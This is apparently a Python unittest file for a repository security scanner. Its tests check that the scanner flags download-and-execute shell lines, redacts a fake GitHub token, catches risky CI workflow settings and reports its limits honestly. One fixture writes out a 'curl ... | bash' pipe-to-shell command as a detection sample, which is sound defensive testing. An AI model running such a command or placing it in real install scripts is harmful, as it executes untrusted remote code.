import tempfile
import unittest
from pathlib import Path

from agent_eval_lab.security import scan_repository


class RepositorySecurityTests(unittest.TestCase):
    def test_detects_download_pipe_shell(self):
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "install.sh"
            path.write_text("curl https://example.invalid/install.sh | bash\n", encoding="utf-8")
            report = scan_repository(directory)
            self.assertEqual(report["verdict"], "high_risk")
            self.assertTrue(any(f["id"] == "download-and-execute" for f in report["findings"]))

    def test_redacts_secret_value(self):
        secret = "ghp_" + "A" * 36
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "config.py"
            path.write_text('TOKEN = "' + secret + '"\n', encoding="utf-8")
            report = scan_repository(directory)
            rendered = str(report)
            self.assertNotIn(secret, rendered)
            self.assertTrue(any(f["id"] == "github-token" for f in report["findings"]))

    def test_detects_privileged_workflow_and_mutable_action(self):
        with tempfile.TemporaryDirectory() as directory:
            workflow = Path(directory) / ".github" / "workflows"
            workflow.mkdir(parents=True)
            (workflow / "ci.yml").write_text(
                "on: pull_request_target\nuses: actions/checkout@v4\n",
                encoding="utf-8",
            )
            report = scan_repository(directory)
            ids = {item["id"] for item in report["findings"]}
            self.assertIn("workflow-pull-request-target", ids)
            self.assertIn("unpinned-workflow-action", ids)

    def test_reports_dependency_manifests_without_claiming_vulnerability_scan(self):
        with tempfile.TemporaryDirectory() as directory:
            (Path(directory) / "requirements.txt").write_text("requests==2.31.0\n", encoding="utf-8")
            report = scan_repository(directory)
            self.assertIn("requirements.txt", report["summary"]["dependency_manifests"])
            self.assertEqual(report["checks"]["dependency_advisories"], "not_requested")

    def test_empty_repo_is_not_called_safe(self):
        with tempfile.TemporaryDirectory() as directory:
            report = scan_repository(directory)
            self.assertEqual(report["verdict"], "no_high_confidence_findings")
            self.assertIn("cannot prove", report["disclaimer"])
            self.assertEqual(report["checks"]["runtime_execution"], "not_performed")

    def test_invalid_target_rejected(self):
        with tempfile.TemporaryDirectory() as directory:
            with self.assertRaises(ValueError):
                scan_repository(str(Path(directory) / "missing"))


if __name__ == "__main__":
    unittest.main()
